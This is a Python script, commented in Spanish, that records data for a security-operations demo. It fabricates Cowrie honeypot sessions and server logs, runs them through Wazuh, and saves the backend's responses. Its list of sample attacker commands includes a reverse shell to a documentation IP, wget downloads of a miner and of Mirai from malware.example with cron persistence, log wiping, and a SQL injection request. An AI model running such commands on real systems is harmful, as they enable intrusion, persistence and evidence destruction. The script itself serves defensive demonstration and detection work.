#!/usr/bin/env python3
"""Graba los datos de la demo pública (frontend/app/src/demo/datos.json).

Nada de lo que enseña la demo está escrito a mano en la consola: este script genera ataques de
ejemplo, los pasa por el motor REAL de Wazuh (wazuh-logtest, con las reglas del repositorio), los
indexa en un Wazuh Indexer y guarda lo que responde el backend REAL a cada petición. Lo único
ficticio es la materia prima:

  · los atacantes usan IP reservadas para documentación (RFC 5737), que no son de nadie, y su país
    es inventado (GEO);
  · los agentes, los usuarios y los incidentes son de un laboratorio imaginario.

Necesita un laboratorio DESECHABLE (borra sus alertas y su base de datos): un manager con las reglas
del repositorio, un indexador sin autenticación y un PostgreSQL vacío.

    cd backend && DATABASE_URL=postgresql+psycopg://… OPENSEARCH_URL=http://… WAZUH_API=https://…:55000 \\
      python ../scripts/demo/grabar.py --manager <contenedor> --laboratorio-desechable
"""
from __future__ import annotations

import argparse
import ast
import asyncio
import json
import os
import random
import re
import subprocess
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path

RAIZ = Path(__file__).resolve().parents[2]
SALIDA = RAIZ / "frontend" / "app" / "src" / "demo" / "datos.json"
sys.path.insert(0, str(RAIZ / "backend"))
os.environ.setdefault("ENV", "development")
os.environ["ADMIN_PASSWORD"] = "Demo-Valhalla-2026!"  # cuenta del laboratorio desechable

azar = random.Random(20261223)  # misma semilla, misma historia
AHORA = datetime.now(timezone.utc).replace(microsecond=0)

# IP de documentación (RFC 5737) con una ubicación FICTICIA
GEO = {
    "203.0.113.14": ("NL", 52.37, 4.9), "203.0.113.77": ("BR", -23.55, -46.63), "203.0.113.120": ("VN", 21.03, 105.85),
    "198.51.100.23": ("US", 39.04, -77.49), "198.51.100.88": ("DE", 50.11, 8.68), "198.51.100.140": ("IN", 19.08, 72.88),
    "192.0.2.45": ("RO", 44.43, 26.1), "192.0.2.101": ("CN", 31.23, 121.47), "192.0.2.200": ("FR", 48.86, 2.35),
    "203.0.113.201": ("ZA", -26.2, 28.05), "198.51.100.210": ("AR", -34.6, -58.38), "192.0.2.17": ("JP", 35.68, 139.69),
}
CLAVES = ["123456", "admin", "root", "password", "toor", "qwerty", "1234", "ubuntu", "raspberry", "P@ssw0rd", "letmein", "server"]
CUENTAS = ["root", "root", "root", "admin", "ubuntu", "pi", "oracle", "test"]
RECON = ["whoami", "uname -a", "cat /proc/cpuinfo", "id", "ps aux", "cat /etc/passwd", "ifconfig"]
ATAQUES = {
    "minero": ["cd /tmp", "wget http://malware.example/xmrig.sh -O /tmp/.x", "chmod +x /tmp/.x", "(crontab -l; echo '*/5 * * * * /tmp/.x') | crontab -"],
    "shell": ["bash -i >& /dev/tcp/198.51.100.23/4444 0>&1", "sudo su -"],
    "huellas": ["iptables -F", "history -c", "rm -rf /var/log/auth.log"],
    "botnet": ["enable", "shell", "cat /proc/mounts", "wget http://malware.example/mirai.arm7"],
}


def sesion(ip: str, inicio: datetime, proto: str, fallos: int, entra: bool, comandos: list[str]) -> list[tuple[datetime, dict]]:
    """Una visita al honeypot, con los campos que escribe Cowrie 3."""
    base = {"session": f"{azar.getrandbits(48):012x}", "protocol": proto, "src_ip": ip, "src_port": azar.randint(30000, 60000),
            "dst_ip": "172.18.0.9", "dst_port": 2222 if proto == "ssh" else 2223, "sensor": "honeypot-01"}
    t, ev = inicio, []

    def poner(eventid: str, espera: float, **campos) -> None:
        nonlocal t
        t += timedelta(seconds=espera)
        ev.append((t, {**base, "eventid": eventid, "timestamp": t.isoformat().replace("+00:00", "Z"), **campos}))

    poner("cowrie.session.connect", 0, message=f"New connection: {ip}")
    if proto == "ssh":
        v = azar.choice(["SSH-2.0-libssh2_1.11.0", "SSH-2.0-Go", "SSH-2.0-paramiko_3.4.0"])
        poner("cowrie.client.version", 1, version=v, message=f"Remote SSH version: {v}")
    for _ in range(fallos):
        u, c = azar.choice(CUENTAS), azar.choice(CLAVES)
        poner("cowrie.login.failed", azar.uniform(1, 3), username=u, password=c, message=f"login attempt [{u}/{c}] failed")
    if entra:
        c = azar.choice(CLAVES)
        poner("cowrie.login.success", 2, username="root", password=c, message=f"login attempt [root/{c}] succeeded")
        for cmd in comandos:
            poner("cowrie.command.input", azar.uniform(2, 9), input=cmd, message=f"CMD: {cmd}")
    poner("cowrie.session.closed", azar.uniform(1, 6), message="Connection lost")
    ev[-1][1]["duration_ms"] = int((t - inicio).total_seconds() * 1000)
    return ev


def historia() -> list[tuple[datetime, str, str, str]]:
    """Siete días de laboratorio: (momento, agente, línea de registro, fichero)."""
    lineas: list[tuple[datetime, str, str, str]] = []
    ips = list(GEO)
    for dia in range(7):
        for n in range(azar.randint(5, 8) if dia else 13):
            # Hoy se reparte por las 24 h (la última, hace minutos); el resto, por su día
            atras = timedelta(hours=n * 1.9 + azar.uniform(.1, 1.1)) if dia == 0 else timedelta(days=dia, hours=azar.uniform(0, 23))
            tipo = azar.choice(["sondeo", "sondeo", "fuerza", "fuerza", "minero", "shell", "huellas", "botnet"]) if (dia, n) != (0, 0) else "minero"
            ip, proto = azar.choice(ips), "telnet" if tipo == "botnet" else "ssh"
            fallos = {"sondeo": azar.randint(0, 3), "fuerza": azar.randint(10, 18)}.get(tipo, azar.randint(3, 12))
            cmds = azar.sample(RECON, 3) + ATAQUES.get(tipo, [])
            for t, ev in sesion(ip, AHORA - atras, proto, fallos, tipo in ATAQUES, cmds):
                lineas.append((t, "honeypot-01", json.dumps(ev, separators=(",", ":")), "/cowrie/var/log/cowrie/cowrie.json"))
        for _ in range(azar.randint(4, 7)):  # ruido normal de servidores
            t = AHORA - timedelta(days=dia, hours=azar.uniform(.2, 23))
            sello, ip = t.strftime("%b %d %H:%M:%S"), azar.choice(ips)
            linea, agente, fichero = azar.choice([
                (f"{sello} srv-web01 sshd[{azar.randint(900, 9000)}]: Failed password for invalid user admin from {ip} port {azar.randint(30000, 60000)} ssh2", "srv-web01", "/var/log/auth.log"),
                (f"{sello} srv-db01 sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/apt update", "srv-db01", "/var/log/auth.log"),
                (f'{ip} - - [{t.strftime("%d/%b/%Y:%H:%M:%S +0000")}] "GET /productos?id=1%20UNION%20SELECT%20clave HTTP/1.1" 200 512 "-" "sqlmap/1.8"', "srv-web01", "/var/log/nginx/access.log"),
                (f'{ip} - - [{t.strftime("%d/%b/%Y:%H:%M:%S +0000")}] "GET /wp-login.php HTTP/1.1" 404 152 "-" "curl/8.5"', "srv-web01", "/var/log/nginx/access.log"),
                (f"{sello} srv-db01 useradd[{azar.randint(900, 9000)}]: new user: name=soporte, UID=1002, GID=1002, home=/home/soporte, shell=/bin/bash", "srv-db01", "/var/log/auth.log"),
            ])
            lineas.append((t, agente, linea, fichero))
    return sorted((x for x in lineas if x[0] <= AHORA), key=lambda x: x[0])


AGENTES = [("001", "honeypot-01", "172.18.0.9", "Debian GNU/Linux", "12"), ("002", "srv-web01", "10.20.0.11", "Ubuntu", "24.04"),
           ("003", "srv-db01", "10.20.0.12", "Ubuntu", "24.04"), ("004", "pc-soporte", "10.20.0.31", "Microsoft Windows 11 Pro", "10.0.26100")]


def analizar(lineas: list, manager: str) -> list[dict]:
    """Pasa cada línea por wazuh-logtest y devuelve las alertas que genera el motor, tal como las indexa Wazuh."""
    r = subprocess.run(["docker", "exec", "-i", manager, "/var/ossec/bin/wazuh-logtest"], input="".join(x[2] + "\n" for x in lineas),
                       capture_output=True, text=True, timeout=600)
    bloques = (r.stdout + r.stderr).split("**Phase 1: Completed pre-decoding.")[1:]
    if len(bloques) != len(lineas):
        sys.exit(f"wazuh-logtest devolvió {len(bloques)} resultados para {len(lineas)} líneas")
    ids, alertas = {a[1]: a[0] for a in AGENTES}, []
    for i, ((t, agente, linea, fichero), b) in enumerate(zip(lineas, bloques)):
        if "**Alert to be generated" not in b:
            continue
        fase3 = dict(re.findall(r"^\t([\w.]+): '(.*)'$", b.split("**Phase 3")[1], re.M))
        lista = lambda k: ast.literal_eval(fase3.get(k, "[]"))  # noqa: E731
        fase2 = dict(re.findall(r"^\t([\w.]+): '(.*)'$", b.split("**Phase 2")[1].split("**Phase 3")[0], re.M))
        data = json.loads(linea) if linea.startswith("{") else {k: v for k, v in fase2.items() if k not in ("name", "parent")}
        alertas.append({
            "@timestamp": t.isoformat(), "timestamp": t.isoformat(), "id": f"{int(t.timestamp())}.{i}",
            "rule": {"id": fase3["id"], "level": int(fase3["level"]), "description": fase3["description"], "groups": lista("groups"),
                     **({"mitre": {k: lista(f"mitre.{k}") for k in ("id", "tactic", "technique")}} if "mitre.id" in fase3 else {})},
            "agent": {"id": ids[agente], "name": agente}, "manager": {"name": "wazuh.manager"}, "location": fichero,
            "decoder": {"name": fase2.get("name", "")}, "full_log": linea,
            "data": {k: str(v) if not isinstance(v, str) else v for k, v in data.items()},
        })
    return alertas


async def grabar(manager: str) -> None:
    import httpx
    from sqlalchemy import text

    import app.main as main
    from app import opensearch_client as osc, report_builder, threat_map
    from app.auth import create_access_token_with_meta
    from app.db import SessionLocal, engine
    from app.models import Base
    from app.settings import settings
    from app.startup import _startup

    alertas = analizar(historia(), manager)
    async with httpx.AsyncClient(base_url=settings.opensearch_url, timeout=60) as ix:
        await ix.delete("/wazuh-alerts-*")
        lotes = "".join(json.dumps({"index": {"_index": f"wazuh-alerts-4.x-{a['timestamp'][:10].replace('-', '.')}", "_id": a["id"]}}) + "\n"
                        + json.dumps(a) + "\n" for a in alertas)
        r = (await ix.post("/_bulk?refresh=true", content=lotes, headers={"content-type": "application/json"})).json()
        if r["errors"]:
            sys.exit(f"El indexador rechazó alertas: {json.dumps(r)[:800]}")
    print(f"{len(alertas)} alertas indexadas")

    # Lo que el laboratorio imaginario no puede dar: ubicación de IP de documentación y agentes
    async def ubicar(ips):
        return {ip: {"country_name": GEO[ip][0], "country_iso_code": GEO[ip][0], "location": {"lat": GEO[ip][1], "lon": GEO[ip][2]}} for ip in ips if ip in GEO}

    async def agentes():
        return [{"id": "000", "name": "wazuh.manager", "ip": "127.0.0.1", "status": "active", "version": "Wazuh v4.9.2", "os": {"name": "Amazon Linux", "version": "2023", "platform": "amzn"},
                 "lastKeepAlive": AHORA.isoformat(), "dateAdd": (AHORA - timedelta(days=60)).isoformat()}] + [
            {"id": i, "name": n, "ip": ip, "status": "disconnected" if n == "pc-soporte" else "active", "version": "Wazuh v4.9.2", "group": ["default"],
             "os": {"name": so, "version": v, "platform": "windows" if "Windows" in so else so.split()[0].lower()}, "node_name": "node01",
             "lastKeepAlive": (AHORA - timedelta(hours=9 if n == "pc-soporte" else 0)).isoformat(), "dateAdd": (AHORA - timedelta(days=40)).isoformat()}
            for i, n, ip, so, v in AGENTES]

    async def si(*_a, **_k):
        return True

    for mod in (osc, report_builder.osc, threat_map.osc):
        mod.geolocate = ubicar
    main.wazuh.get_agents = agentes
    import app.routers.siem as siem
    siem._container_running = si
    main.limiter.enabled = False
    from app.security import rate_limiter
    rate_limiter.record_request = lambda _ip: True  # la carga inicial supera las 60 escrituras por minuto

    async with engine.begin() as c:
        await c.run_sync(Base.metadata.drop_all)
    await _startup()

    token = create_access_token_with_meta("admin")[0]
    api = httpx.AsyncClient(transport=httpx.ASGITransport(app=main.app), base_url="http://demo", timeout=120,
                            headers={"X-CSRF-Token": "x", "Authorization": f"Bearer {token}"}, cookies={"csrf_token": "x"})

    async def pide(metodo: str, ruta: str, cuerpo=None):
        r = await api.request(metodo, ruta, json=cuerpo)
        if r.status_code >= 400:
            sys.exit(f"{metodo} {ruta}: {r.status_code} {r.text[:300]}")
        return r.json()

    # Equipo e incidentes de ejemplo, creados con la propia API
    equipo = {}
    for nombre, rol, rango in (("ana_torres", "analista", "L2 Analyst"), ("marcos_gil", "analista", "L1 Analyst"), ("lucia_vega", "reporter", "Reporter"), ("auditoria", "viewer", "Auditor")):
        equipo[nombre] = (await pide("POST", "/api/users", {"username": nombre, "email": f"{nombre}@example.com", "role": rol, "security_rank": rango, "password": "Demo-Valhalla-2026!"}))["id"]
    recientes = await pide("GET", "/api/wazuh/recent-alerts?limit=500&hours=168")
    abiertos: dict[int, dict] = {}
    for a in [x for x in recientes if x["severity"] in ("critical", "high")]:
        r = await pide("POST", "/api/tickets/from-alert", {k: a[k] for k in ("description", "source_ip", "agent_name", "timestamp", "severity", "rule_id", "rule_level")} | {"alert_id": a["id"]})
        if r["outcome"] == "created":
            abiertos[r["ticket_id"]] = a
        if len(abiertos) >= 11:
            break
    async with SessionLocal() as db:
        for tid, a in abiertos.items():  # el incidente nace minutos después de su alerta
            nace = datetime.fromisoformat(a["timestamp"]) + timedelta(minutes=azar.randint(2, 12))
            await db.execute(text("UPDATE tickets SET created_at=:t, updated_at=:t WHERE id=:i"), {"t": min(nace, AHORA), "i": tid})
            await db.execute(text("UPDATE ticket_events SET created_at=:t WHERE ticket_id=:i"), {"t": min(nace, AHORA), "i": tid})
        await db.commit()
    ids, personas = sorted(abiertos, key=lambda i: abiertos[i]["timestamp"]), [equipo["ana_torres"], equipo["marcos_gil"]]
    for n, tid in enumerate(ids[:-3]):
        await pide("POST", f"/api/tickets/{tid}/assign", {"assigned_to_id": personas[n % 2]})
        await pide("POST", f"/api/tickets/{tid}/comments", {"text": azar.choice(["Reviso la sesión completa en Honeypots.", "IP repetida esta semana: la paso a vigilancia.", "Sin impacto fuera del señuelo."])})
        if n < 5:
            await pide("POST", f"/api/tickets/{tid}/resolve", {"resolution_notes": "Actividad contenida en el honeypot. IP bloqueada y añadida a la lista.", "classification": "false_positive" if n == 2 else "true_positive"})
        elif n < 7:
            await pide("PUT", f"/api/tickets/{tid}", {"status": "in_progress"})
    async with SessionLocal() as db:
        for n, tid in enumerate(ids[:5]):
            await db.execute(text("UPDATE tickets SET resolved_at = LEAST(created_at + (:m * interval '1 minute'), now()) WHERE id=:i"), {"m": [95, 210, 40, 330, 150][n], "i": tid})
        await db.commit()
    for ip in ("192.0.2.45", "203.0.113.77"):
        await pide("POST", "/api/firewall/block", {"ip": ip, "reason": "Fuerza bruta reiterada"})
    for ip in ("198.51.100.23", "192.0.2.101"):
        await pide("POST", "/api/ioc", {"value": ip, "ioc_type": "ip", "status": "watchlist", "tags": ["honeypot"]})
    await pide("POST", "/api/ioc", {"value": "malware.example", "ioc_type": "domain", "status": "blocked", "tags": ["descarga"]})
    for u, t in (("ana_torres", "Buenos días. Ayer entraron dos bots de Telnet; los dos cayeron en el señuelo."), ("marcos_gil", "Visto. He cerrado los de fuerza bruta y dejo en curso el del minero.")):
        await api.post("/api/chat", json={"text": t}, headers={"Authorization": f"Bearer {create_access_token_with_meta(u)[0]}"})
    ini, fin = (AHORA - timedelta(days=7)).isoformat(), (datetime.now(timezone.utc) + timedelta(minutes=1)).isoformat()
    await pide("POST", "/api/reports/generate", {"start": ini, "end": fin, "tlp": "AMBER", "include_ai_summary": False, "kind": "soc"})

    respuestas: dict[str, object] = {}

    async def guarda(ruta: str, clave: str | None = None):
        r = await api.get(ruta)
        if r.status_code == 200:
            respuestas[clave or ruta] = r.json()
        else:
            print(f"  sin grabar {ruta}: {r.status_code} {r.text[:120]}")
        return respuestas.get(clave or ruta)

    for h in (1, 24, 168):  # las ventanas que ofrece la consola
        for ruta in ("dashboard", "threat-map", "honeypot/overview", "honeypot/sessions", "wazuh/mitre", "mitre/navigator-layer", "lsa/alerts"):
            await guarda(f"/api/{ruta}?hours={h}")
        await guarda(f"/api/wazuh/recent-alerts?limit=500&hours={h}", f"/api/wazuh/recent-alerts?hours={h}")
        await guarda(f"/api/wazuh/top-attackers?limit=20&hours={h}", f"/api/wazuh/top-attackers?hours={h}")
    for h, i in ((1, "5m"), (24, "1h"), (168, "1h"), (168, "6h")):
        await guarda(f"/api/wazuh/alert-volume?hours={h}&interval={i}")
    for s in respuestas["/api/honeypot/sessions?hours=168"]:
        await guarda(f"/api/honeypot/sessions/{s['session']}")
    for q in await guarda("/api/hunting/queries"):
        for h in (24, 168, 720):
            await guarda(f"/api/hunting/run/{q['id']}?hours={h}")
    for ruta in ("auth/me", "auth/me/session", "auth/me/activity", "team", "users", "presence", "tickets", "ioc", "firewall/blocked", "agents", "agents/vulnerability-summary", "wazuh/services",
                 "health/integrations", "metrics/soc", "monitors", "monitors/activity?hours=24", "runbooks", "chat/global", "audit", "reports", "settings", "invites/pending", "lsa/endpoints",
                 "users/me/vt-api-key", "users/me/abuseipdb-api-key", "cve/latest?limit=50"):
        await guarda(f"/api/{ruta}", f"/api/{ruta}".replace("/cve/latest?limit=50", "/cve/latest"))
    for t in respuestas["/api/tickets"]:
        await guarda(f"/api/tickets/{t['id']}/timeline")
    for c in (respuestas["/api/cve/latest"] or [])[:20]:  # las que pide la vista de vulnerabilidades
        await guarda(f"/api/cve/{c['id']}/enrich")
    for i in respuestas["/api/reports"]:
        rid = i.get("report_id") or i["id"]
        await guarda(f"/api/reports/{rid}")
        await guarda(f"/api/reports/{rid}/verify")
    from urllib.parse import quote
    await guarda(f"/api/reports/executive?start={quote(ini)}&end={quote(fin)}", "/api/reports/executive")
    await guarda(f"/api/reports/grc?start={quote(ini)}&end={quote(fin)}", "/api/reports/grc")

    # Piezas que el laboratorio de grabación no levanta: se dice, no se simula su estado
    for pieza in ("dashboard", "ollama"):
        respuestas["/api/health/integrations"][pieza] = {"status": "info", "latency_ms": 0, "error": "No incluido en la demostración"}

    SALIDA.parent.mkdir(exist_ok=True)
    SALIDA.write_text(json.dumps({"grabado": datetime.now(timezone.utc).isoformat(), "respuestas": respuestas}, ensure_ascii=False, separators=(",", ":")), encoding="utf-8")
    print(f"{len(respuestas)} respuestas en {SALIDA.relative_to(RAIZ)} ({SALIDA.stat().st_size / 1024:.0f} KB)")
    await engine.dispose()


if __name__ == "__main__":
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--manager", required=True, help="contenedor del manager con las reglas del repositorio")
    p.add_argument("--laboratorio-desechable", action="store_true", help="confirma que se pueden borrar las alertas y la base de datos")
    a = p.parse_args()
    if not a.laboratorio_desechable:
        sys.exit("Este script BORRA las alertas del indexador y la base de datos: añade --laboratorio-desechable si es lo que quieres.")
    if sys.platform == "win32":
        asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())
    asyncio.run(grabar(a.manager))
